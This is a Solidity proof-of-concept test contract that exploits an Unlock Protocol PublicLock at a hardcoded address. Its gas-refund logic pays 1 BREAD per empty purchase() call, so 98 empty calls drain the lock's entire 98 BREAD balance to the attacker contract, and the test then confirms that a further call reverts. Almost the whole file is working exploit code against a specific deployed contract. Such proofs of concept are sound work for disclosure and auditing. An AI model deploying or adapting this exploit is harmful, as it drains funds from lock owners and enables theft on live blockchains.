// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
}

interface IPublicLock {
    function gasRefundValue() external view returns (uint256);
    function tokenAddress() external view returns (address);
    function keyPrice() external view returns (uint256);
    function maxNumberOfKeys() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function publicLockVersion() external view returns (uint16);
    function schemaVersion() external view returns (uint256);
    function name() external view returns (string memory);
    function purchase(
        uint256[] calldata _values,
        address[] calldata _recipients,
        address[] calldata _referrers,
        address[] calldata _keyManagers,
        bytes[] calldata _data
    ) external payable returns (uint256[] memory);
}

contract UnlockPoC {
    address constant LOCK = 0x3448aA0B400d7BBbbc42B8be7063c46592C4aa19;
    address constant BREAD = 0xa555d5344f6FB6c65da19e403Cb4c1eC4a1a5Ee3;

    function testExploitEmptyPurchaseDrainsGasRefund() public {
        IPublicLock lock = IPublicLock(LOCK);
        IERC20 bread = IERC20(BREAD);

        require(lock.publicLockVersion() == 14, "unexpected lock version");
        require(lock.schemaVersion() == 14, "schema outdated");
        require(lock.gasRefundValue() == 1e18, "gasRefundValue != 1 BREAD");
        require(lock.tokenAddress() == BREAD, "unexpected token");
        require(lock.maxNumberOfKeys() > lock.totalSupply(), "sold out");

        uint256 lockBefore = bread.balanceOf(LOCK);
        uint256 attackerBefore = bread.balanceOf(address(this));
        require(lockBefore == 98e18, "expected 98 BREAD at pin");

        // 98 empty purchases, each triggers _refundGas() paying 1 BREAD to msg.sender.
        for (uint256 i = 0; i < 98; i++) {
            lock.purchase(
                new uint256[](0),
                new address[](0),
                new address[](0),
                new address[](0),
                new bytes[](0)
            );
        }

        require(bread.balanceOf(LOCK) == 0, "lock not drained");
        require(bread.balanceOf(address(this)) - attackerBefore == 98e18, "attacker did not gain 98 BREAD");

        // 99th empty purchase reverts because the lock has no BREAD left to pay the refund.
        (bool ok, ) = LOCK.call(
            abi.encodeWithSelector(
                IPublicLock.purchase.selector,
                new uint256[](0),
                new address[](0),
                new address[](0),
                new address[](0),
                new bytes[](0)
            )
        );
        require(!ok, "expected revert after drain");
    }
}
